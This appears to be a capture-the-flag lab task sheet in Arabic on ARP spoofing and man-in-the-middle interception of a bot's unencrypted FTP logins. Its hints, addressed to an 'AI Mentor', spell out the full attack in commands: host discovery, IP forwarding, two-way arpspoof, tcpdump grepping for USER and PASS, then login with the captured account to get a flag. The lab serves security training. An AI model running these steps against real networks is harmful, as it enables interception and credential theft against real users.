# Lab 06 — ARP Spoofing / MITM (Hard) · Network

في الشبكة جهاز آلي (`bot`) يسجّل الدخول دورياً إلى خدمة على `target` ببروتوكول غير مشفّر.
اعترض الاتصال بينهما (Man-in-the-Middle)، التقط بيانات الدخول، ثم استخدمها لقراءة العلم.

## تلميحات (للـ AI Mentor)
1. اكتشف عناوين الجيران: `nmap -sn <subnet>` أو `arp-scan`. حدّد `bot` و`target`.
2. فعّل التمرير: `sysctl -w net.ipv4.ip_forward=1`.
3. سمّم الـ ARP بالاتجاهين: `arpspoof -t <bot> <target>` و`arpspoof -t <target> <bot>`.
4. التقط: `tcpdump -i eth0 -A port 21 | grep -Ei 'USER|PASS'`.
5. ادخل: `ftp target` ببيانات `svc_backup`، ثم `get flag.txt`.
